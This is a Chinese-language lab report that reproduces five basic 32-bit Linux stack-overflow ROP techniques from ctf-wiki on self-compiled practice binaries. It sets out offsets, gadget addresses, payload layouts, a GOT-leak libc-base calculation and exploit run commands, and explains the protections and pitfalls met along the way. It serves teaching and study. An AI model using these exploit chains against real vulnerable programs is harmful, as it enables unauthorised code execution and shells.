# 实验 2A（任务一）实验报告：Linux 平台基础 ROP 利用复现

| 项目 | 内容 |
|------|------|
| 实验名称 | Linux x86 栈溢出与基础 ROP 利用（ret2text / ret2shellcode / ret2syscall / ret2libc2 / ret2libc3） |
| 实验类型 | 复现型（5 种技术） |
| 实验环境 | WSL2 · Ubuntu 22.04（x86_64 内核 6.18），32 位实验程序 |
| 完成日期 | 2026-12 |
| 参考来源 | ctf-wiki《基本 ROP》：https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/basic-rop/ |

---

## 一、实验目的

1. 理解32位Linux下函数调用栈的布局，掌握通过栈缓冲区溢出劫持返回地址的方法。

2. 理解NX、PIE、Stack Canary、RELRO、ASLR等保护机制的含义及其对利用方式的影响。

3. 复现并掌握基础 ROP 利用技术，明确各自的适用前提与构造思路：

   | 技术 | 适用前提 | 核心手段 |
   |------|----------|----------|
   | ret2text | `.text` 中已有可用代码（如 `system("/bin/sh")`） | 返回地址直接指向已有代码 |
   | ret2shellcode | 存在可写可执行内存 | 注入并执行shellcode |
   | ret2syscall | 既无可用函数也无`/bin/sh`，但有足够gadgets | 布置寄存器后`int 0x80`发系统调用 |
   | ret2libc2 | 有`system`但无`/bin/sh`字符串 | 先`gets`写入字符串再`system` |
   | ret2libc3 | 既无`system`也无`/bin/sh`，ASLR开启 | GOT泄漏libc基址后二次利用 |

---

## 二、实验环境

| 项目 | 版本/说明 |
|------|-----------|
| 操作系统 | WSL2 Ubuntu 22.04 LTS（内核 6.18.33，x86_64） |
| 编译器 | gcc 11.4.0 + `gcc-multilib`（支持 `-m32`） |
| libc | glibc 2.35（实际加载 `/lib/i386-linux-gnu/libc.so.6`，路径以 `/proc/<pid>/maps` 为准） |
| 调试/分析 | gdb 12.1、checksec、ROPgadget |
| 利用框架 | Python 3.10 + pwntools 4.15.1 |
| ASLR | 开启（`/proc/sys/kernel/randomize_va_space = 2`） |

所有实验程序均为 **i386-32-little** 架构。统一编译参数：

```bash
gcc -m32 -mpreferred-stack-boundary=2 -fno-stack-protector -no-pie -o <out> <src.c>
```

- `-m32`：生成 32 位程序，与 ctf-wiki 例题架构一致；
- `-mpreferred-stack-boundary=2`：关闭 gcc 默认的 16 字节栈对齐，使函数以简单的 `leave; ret` 收尾，**偏移稳定可预测**（详见第六节问题 1）；
- `-fno-stack-protector`：关闭 Canary；
- `-no-pie`：关闭 PIE，使 `.text/.plt/.got` 地址固定。

> 说明：原始二进制基于 glibc 2.23（Ubuntu 16.04）。本实验在 glibc 2.35 上重新编译，**所有偏移与地址均以本文件夹中实际二进制为准**，并已逐一实测记录于下文。

---

## 三、实验原理

### 3.1 栈溢出与返回地址劫持

32 位 cdecl 调用约定下，函数序言为 `push ebp; mov ebp,esp; push ebx; sub esp,N`，局部缓冲区位于 `[ebp-N]` 附近；函数返回时执行 `leave`（`mov esp,ebp; pop ebp`）与 `ret`（弹出返回地址到 eip）。若程序使用无长度限制的 `gets()`，超长输入可覆盖：

```
低地址                                                       高地址
+----------------+----------+-----------+----------------+
|  buf (局部数组) | saved ebx | saved ebp | 返回地址(ret)   |
+----------------+----------+-----------+----------------+
        ↑ 溢出方向 ────────────────────────────────┘
```

把返回地址改写为目标 gadget / 函数地址，即可控制程序执行流。

### 3.2 保护机制与本实验的对应关系

| 保护 | 含义 | 本实验中的体现 |
|------|------|----------------|
| NX | 栈/数据页不可执行 | 5 个程序均开启，故不能直接在栈上执行 shellcode（ret2shellcode 改用 mprotect） |
| PIE | 代码段地址随机化 | 全部关闭（`-no-pie`），`.text/.plt/.got` 地址固定 |
| Canary | 栈上插入探测值，防止返回地址被覆盖 | 全部关闭（`-fno-stack-protector`） |
| RELRO | Partial：GOT 可写 | 全部为 Partial RELRO，ret2libc3 可读取 GOT 泄漏地址 |
| ASLR | 栈/libc 基址随机化 | 开启；ret2libc3 通过泄漏绕过 |

### 3.3 ROP 与 gadget

ROP（Return-Oriented Programming）以 `ret` 结尾的指令片段（gadget）为“积木”，通过连续覆盖返回地址把它们串成链，从而在不注入新代码的前提下任意布置寄存器、调用函数或系统调用。本实验使用 `ROPgadget` 搜索 gadget。

### 3.4 五类技术的关系

- **ret2text**：最简单——目标代码已存在，只需跳过去；
- **ret2shellcode**：目标代码自己写，但需要可执行内存；
- **ret2syscall**：不依赖 libc，直接发起 `execve` 系统调用；
- **ret2libc1**（本实验未选做）：有 `system` 且有 `/bin/sh`，是最简单的 libc 利用；
- **ret2libc2 / ret2libc3**：逐步移除“`/bin/sh` 字符串”“`system` 地址”两个便利条件，最终演化为需要泄漏 libc 的完整利用。

> 本实验按任务要求复现 5 种：ret2text、ret2shellcode、ret2syscall、ret2libc2、ret2libc3。

---

## 四、实验内容与结果

每个任务实现目录包含：`*.c`（源码）、编译产物（二进制）、`exp_*.py`（利用脚本）、`result.txt`（checksec 信息 + 实际拿到 shell 的 `id` 输出）。以下“运行结果”均摘自对应 `result.txt`。

### 4.1 ret2text

**（1）漏洞与目标代码**

`ret2text/ret2text.c` 的 `main()` 中 `gets(buf)` 无长度限制；`secure()` 内存在 `system("/bin/sh")` 调用：

```c
void secure(void) {
    ...
    if (input == secretcode)
        system("/bin/sh");      // 目标：直接跳到这条调用
}
```

**（2）保护检查**

```
Arch:       i386-32-little
RELRO:      Partial RELRO
Stack:      No canary found
NX:         NX enabled
PIE:        No PIE (0x8048000)
```

**（3）漏洞定位**

```bash
cd ret2text
objdump -d -M intel ret2text | sed -n "/<main>:/,/ret/p"     # buf 位于 [ebp-0x68]
objdump -d -M intel ret2text | sed -n "/<secure>:/,/ret/p"   # 定位 system 调用
ROPgadget --binary ret2text --string "/bin/sh"               # "/bin/sh" = 0x0804a00b
```

- `buf` 位于 `[ebp-0x68]`，`-mpreferred-stack-boundary=2` 下序言先 `push ebx`，故布局为：`buf(100)` → `saved ebx` → `saved ebp` → 返回地址；
- `secure()` 中 `system` 调用序列的起始地址为 **`0x0804923e`**：
  `lea eax,[ebx-0x1ff5]`（取 `"/bin/sh"`）→ `push eax` → `call system@plt`；
- 该处使用 **ebx 相对寻址**（PIE 风格的代码生成），因此必须先恢复 `ebx = GOT 基址 0x0804c000`，否则字符串地址错误。

**（4）payload 构造**

```
[ 'A' × 100 ][ ebx = 0x0804c000 ][ 'B' × 4 (saved ebp) ][ ret = 0x0804923e ]
   buf(100)      [ebp-4]              [ebp]                   [ebp+4]
```

共 112 字节，返回地址位于偏移 **108**。

**（5）运行结果**（摘自 `ret2text/result.txt`）

```
Maybe I will tell you next time !uid=1000(archer) gid=1000(archer) groups=1000(archer),...
```

成功执行 `id`，说明返回地址劫持成功、`system("/bin/sh")` 生效。

---

### 4.2 ret2shellcode

**（1）背景与思路**

传统 ret2shellcode 依赖“可写且可执行”的内存段。现代内核（Ubuntu 22.04 / 内核 6.x）默认不再为程序提供 RWX 段，`-z execstack` 也只让栈可执行。因此本实验采用 ctf-wiki 给出的现代解法：程序自己调用 `mprotect()` 把全局缓冲 `buf2` 所在页改为 RWX，再把 shellcode 复制到 `buf2` 并跳转执行。

`ret2shellcode/ret2shellcode.c` 关键逻辑：

```c
int pagesize = sysconf(_SC_PAGESIZE);
mprotect((void *)((unsigned int)buf2 & ~(pagesize-1)), pagesize,
         PROT_READ | PROT_WRITE | PROT_EXEC);   // 使 buf2 所在页可执行
printf("buf2 address: %p\n", buf2);             // 泄漏 buf2 地址
gets(buf);
strncpy(buf2, buf, 100);                        // shellcode 复制到 buf2
```

（`ret2shellcode_classic.c` 为 ctf-wiki 旧内核原版，在现代内核上已经不可用。）

**（2）保护检查**（摘自 `ret2shellcode/result.txt`）

```
Arch:       i386-32-little
RELRO:      Partial RELRO
Stack:      No canary found
NX:         NX enabled
PIE:        No PIE (0x8048000)
```

> 注意：`mprotect` 是运行时修改页权限，静态 checksec 仍显示 NX enabled，二者并不矛盾。

**（3）漏洞定位**

- `buf` 位于 `[ebp-0x6c]`，返回地址偏移 **112**；
- `buf2` = `0x0804c060`（`.bss`）。

**（4）payload 构造**

```
[ shellcode (asm(shellcraft.sh())) ][ NOP 填充至 112 字节 ][ ret = buf2 ]
```

即 `shellcode.ljust(112, b"\x90") + p32(buf2)`。shellcode 由 pwntools `shellcraft.sh()` 生成（x86 32 位 `execve("/bin/sh")`）。

**（5）运行结果**（摘自 `ret2shellcode/result.txt`）

```
[+] buf2 -> 0x804c060
bye bye ~uid=1000(archer) gid=1000(archer) groups=1000(archer),...
```

程序打印的提示 `bye bye ~` 后紧接着 `id` 输出，说明控制流已转入 `buf2` 处的 shellcode。

---

### 4.3 ret2syscall

**（1）思路**

程序既没有 `system`，也没有可执行 shellcode 的环境；但它包含 `"/bin/sh"` 字符串（全局变量 `shell`）。利用 ROP 链布置寄存器后执行 `int 0x80` 完成：

```
execve("/bin/sh", NULL, NULL)
```

32 位 x86 系统调用约定：`eax = 0xb`（execve 号）、`ebx = "/bin/sh"`、`ecx = 0`、`edx = 0`。

**（2）保护检查**（摘自 `ret2syscall/result.txt`）

```
Arch:       i386-32-little
RELRO:      Partial RELRO
Stack:      Canary found
NX:         NX enabled
PIE:        No PIE (0x8048000)
```

> `Canary found` 是**静态链接的误报**：静态 glibc 内含 `__stack_chk_fail` 符号，checksec 据此判定；实际的 `main` 无 canary（反汇编中无 `fs:0x28` 读写），不影响利用。

**（3）gadget 搜索**（静态编译以获得足够 gadget）

```bash
cd ret2syscall
ROPgadget --binary rop --only "pop|ret" | grep -E "pop eax|pop edx|pop ebx"
ROPgadget --binary rop --opcode "cd80"          # 找 int 0x80
ROPgadget --binary rop --string "/bin/sh"
```

| gadget | 地址 |
|--------|------|
| `pop eax ; ret` | `0x080b454a` |
| `pop ecx ; add al, 0xf6 ; ret` | `0x0805e94f` |
| `pop edx ; ret` | `0x08060b41` |
| `pop ebx ; pop esi ; pop edi ; pop ebp ; ret` | `0x0804993a` |
| `int 0x80` | `0x0804b021` |
| `"/bin/sh"` | `0x080b9008` |

**（4）payload 构造**（偏移 **108**）

```
'A'×108
 + pop_ecx + 0            # ecx = 0
 + pop_eax + 0xb          # eax = 11 (execve)
 + pop_edx + 0            # edx = 0
 + pop_ebx4 + binsh + 0+0+0   # ebx = "/bin/sh"，esi/edi/ebp 填 0
 + int_0x80
```

> 顺序细节：`pop ecx` 的 gadget 带 `add al, 0xf6`，会破坏 `al`，所以必须**先设 ecx、后设 eax**。

**（5）运行结果**（摘自 `ret2syscall/result.txt`）

```
uid=1000(archer) gid=1000(archer) groups=1000(archer),...
```

无任何程序提示输出而直接得到 `id` 结果，说明 `execve` 已替换进程映像。

---

### 4.4 ret2libc2

**（1）思路**

程序因 `secure()` 中调用了 `system("no_shell_QQ")` 而保留 `system@plt`，但程序中**没有** `"/bin/sh"` 字符串。因此需要两步：

1. 调用 `gets(buf2)` 把 `"/bin/sh"` 写入 `.bss`；
2. 调用 `system(buf2)` 获得 shell。

由于 `gets` 与 `system` 均为 cdecl，需要在调用间清理 `gets` 的 1 个参数，使用 `pop ebx ; ret` 弹出该参数。

**（2）保护检查**（摘自 `ret2libc2/result.txt`）

```
Arch:       i386-32-little
RELRO:      Partial RELRO
Stack:      No canary found
NX:         NX enabled
PIE:        No PIE (0x8048000)
```

**（3）关键地址**（偏移 **108**）

- `gets@plt` = `0x08049060`、`system@plt` = `0x08049090`
- `pop ebx ; ret` = `0x08049022`
- `buf2` = `0x0804c060`

**（4）payload 构造**

```
'A'×108
 + gets_plt + pop_ebx + buf2          # gets(buf2)，返回后 pop ebx 清参数
 + system_plt + 0xdeadbeef + buf2     # system(buf2)，deadbeef 为占位返回地址
```

栈的变化：`gets` 返回时 `esp` 指向 `pop_ebx`，`[esp+4] = buf2` 作为参数；`pop ebx` 弹出 `system_plt` 的占位值后 `ret` 到 `system_plt`，此时 `[esp+4] = buf2` 作为 `system` 参数。随后脚本再发送一行 `"/bin/sh"` 供 `gets` 读取。

**（5）运行结果**（摘自 `ret2libc2/result.txt`）

```
uid=1000(archer) gid=1000(archer) groups=1000(archer),...
```

---

### 4.5 ret2libc3

**（1）思路**

程序既无 `system` 也无 `"/bin/sh"`，且 ASLR 开启。利用 libc 的两个性质：

- libc 内各符号**相对偏移固定**；
- ASLR 只随机化基址，页内偏移不变。

因此先泄漏一个已解析函数的 GOT 值，反推出 libc 基址，再计算 `system` 与 `/bin/sh` 地址，二次溢出拿 shell。

**（2）保护检查**（摘自 `ret2libc3/result.txt`）

```
Arch:       i386-32-little
RELRO:      Partial RELRO
Stack:      No canary found
NX:         NX enabled
PIE:        No PIE (0x8048000)
```

**（3）关键地址**（偏移 **108**）

- `puts@plt` = `0x08049080`；`__libc_start_main@got` = `0x0804c00c`；`_start` = `0x080490d0`；
- 本机 glibc 2.35 实际加载的是 `/lib/i386-linux-gnu/libc.so.6`（`/usr/lib/i386-linux-gnu/libc.so.6` 的软链）：`system = 0x48180`、`__libc_start_main = 0x21560`、`"/bin/sh" = 0x1bd0d5`。
- **注意**：不同机器上 32 位 libc 的路径可能不同（本机还存在 `/lib32/libc.so.6`，其偏移为 `0x47cd0`，但并非实际加载文件）。因此 exploit 不硬编码路径，而是启动进程后从 `/proc/<pid>/maps` 找到真正加载的 `libc.so.6`，再用 `ELF(该路径)` 解析偏移——这样在任何环境下都能自适应。

**（4）两阶段 payload**

第一阶段（泄漏 + 重启程序）：

```
'A'×108 + puts_plt + _start + __libc_start_main@got
```

`puts` 输出 GOT 中 `__libc_start_main` 的真实地址后返回 `_start`，程序重新开始，获得第二次溢出机会。

第二阶段（计算并利用）：

```python
libc_base = leaked - libc.symbols["__libc_start_main"]
system    = libc_base + libc.symbols["system"]
binsh     = libc_base + next(libc.search(b"/bin/sh\x00"))
payload2  = 'A'*108 + p32(system) + p32(0xdeadbeef) + p32(binsh)
```

**（5）运行结果**（摘自 `ret2libc3/result.txt`）

```
[+] libc_base  -> 0xf7d70000
uid=1000(archer) gid=1000(archer) groups=1000(archer),...
```

脚本打印出泄漏计算得到的 `libc_base`，随后 `system("/bin/sh")` 成功执行 `id`。由于 ASLR 每次运行基址不同，`libc_base` 的具体值会变化，但利用逻辑不变。

---

## 五、实验结果汇总

| 技术 | checksec 要点 | 利用依赖 | 偏移 |
|------|---------------|----------|------|
| ret2text | NX on / No PIE / No canary | `secure()` 中 `system("/bin/sh")` + 恢复 ebx | 108 |
| ret2shellcode | NX on（运行时 mprotect）/ No PIE | `buf2` 可执行 + shellcode | 112 |
| ret2syscall | NX on / No PIE / Canary 误报 | 静态二进制 gadgets + `int 0x80` | 108 |
| ret2libc2 | NX on / No PIE / No canary | `gets@plt` + `system@plt` + `pop ebx` | 108 |
| ret2libc3 | NX on / No PIE / No canary | GOT 泄漏 + libc 偏移计算（ASLR 开启） | 108 |

五个 `result.txt` 中的 `uid=1000(archer)` 均为成功获取 shell 的凭证；各文件的 checksec 段与运行输出已在上文第四节逐条引用。

---

## 六、遇到的问题与分析

1. **gcc 的 16 字节栈对齐导致偏移不可预测。**
   默认 `-O0` 下 gcc 会插入 `and esp,0xfffffff0` 等对齐指令，函数收尾方式不同，缓冲区偏移随之变化。统一加 `-mpreferred-stack-boundary=2` 后，函数恢复为 `push ebp; mov ebp,esp; push ebx; sub esp,N` 的简单形式，偏移稳定（如 `[ebp-0x68]`）。

2. **`int 0x80` 地址含换行字节。**
   `ret2syscall` 中最初选用 `0x08049c0a`，但地址最后一字节 `0x0a` 是换行符，`gets()` 读到即截断，payload 被破坏。改用 `0x0804b021` 后正常。

3. **静态链接的 checksec 假象。**
   `rop` 静态链接后 checksec 报告 `Canary found`，实为静态 glibc 中的 `__stack_chk_fail` 符号导致，反汇编确认 `main` 并无 canary 检查。

4. **现代内核不再提供 RWX 段。**
   经典 ret2shellcode 在 Ubuntu 22.04 上不可用；改用程序内 `mprotect(buf2页, RWX)` 的现代写法（与 ctf-wiki 一致），并在运行时泄漏 `buf2` 地址。

5. **glibc 版本差异导致地址全部重算。**
   原题基于 glibc 2.23，本实验为 2.35，`system`、`__libc_start_main`、`/bin/sh` 的偏移均不同；ret2libc3 启动进程后从 `/proc/<pid>/maps` 解析实际加载的 libc 路径再 `ELF()` 取偏移，避免路径/版本硬编码错误。

6. **ret2text 的 ebx 相对寻址。**
   目标代码用 `lea eax,[ebx-0x1ff5]` 取字符串，必须把 `ebx` 恢复为 GOT 基址 `0x0804c000`，否则跳转后解引用崩溃——这是 32 位 PIE 风格代码在非 PIE 下的遗留寻址方式。

---

## 七、实验结论

1. 5 种基础 ROP 技术在本地环境全部复现成功，均获得交互式 shell，验证了对栈溢出、返回地址覆盖与 ROP 链构造的理解。
2. 利用方式的选择**完全取决于程序已有的条件**：有没有可跳转的代码、有没有可执行内存、有没有 `system`、有没有 `/bin/sh`、地址是否随机。随着便利条件逐个消失（ret2libc1 → 2 → 3），利用逐步从“直接跳转”演化为“泄漏 + 计算 + 二次利用”。
3. 保护机制并非孤立：NX 逼出 ROP/syscall，PIE/ASLR 逼出信息泄漏，Partial RELRO 则为 GOT 泄漏提供了条件。理解各保护之间的组合关系，是分析真实目标的前提。
4. 复现过程中踩到的 gcc 对齐、`0x0a` 字节截断、静态链接误报、 glibc 版本差异等问题说明：**CTF 题目的“标准答案”必须结合本地二进制重新验证**，偏移与地址应以实际 `checksec/objdump/ROPgadget` 结果为准。

---

## 附录 A：复现步骤

前提环境：

```bash
# Windows 主机（需管理员权限）
wsl -d Ubuntu-22.04 -u root -e bash -lc "apt-get update && apt-get install -y gcc-multilib gdb python3-pip"
wsl -d Ubuntu-22.04 -e bash -lc "cp -r '/mnt/c/Users/<用户名>/Desktop/.../2A/basic-rop' ~/"

# WSL 内
pip3 install --user pwntools ROPgadget
pip3 install --user checksec.py
```

复现指令：

```bash
cd ret2text
gcc -m32 -mpreferred-stack-boundary=2 -fno-stack-protector -no-pie -o ret2text ret2text.c
printf "id\nexit\n" | python3 exp_ret2text.py

cd ../ret2shellcode
gcc -m32 -mpreferred-stack-boundary=2 -fno-stack-protector -no-pie -o ret2shellcode ret2shellcode.c
printf "id\nexit\n" | python3 exp_ret2shellcode.py

cd ../ret2syscall
gcc -m32 -mpreferred-stack-boundary=2 -fno-stack-protector -static -no-pie -o rop rop.c
printf "id\nexit\n" | python3 exp_ret2syscall.py

cd ../ret2libc2
gcc -m32 -mpreferred-stack-boundary=2 -fno-stack-protector -no-pie -o ret2libc2 ret2libc.c
printf "id\nexit\n" | python3 exp_ret2libc2.py

cd ../ret2libc3
gcc -m32 -mpreferred-stack-boundary=2 -fno-stack-protector -no-pie -o ret2libc3 ret2libcGOT.c
printf "id\nexit\n" | python3 exp_ret2libc3.py
```

> 编译时出现 `implicit declaration of function 'gets'` 和 `gets is dangerous` 警告属正常现象（题目故意使用 `gets`，glibc 2.35 头文件已移除其声明）。
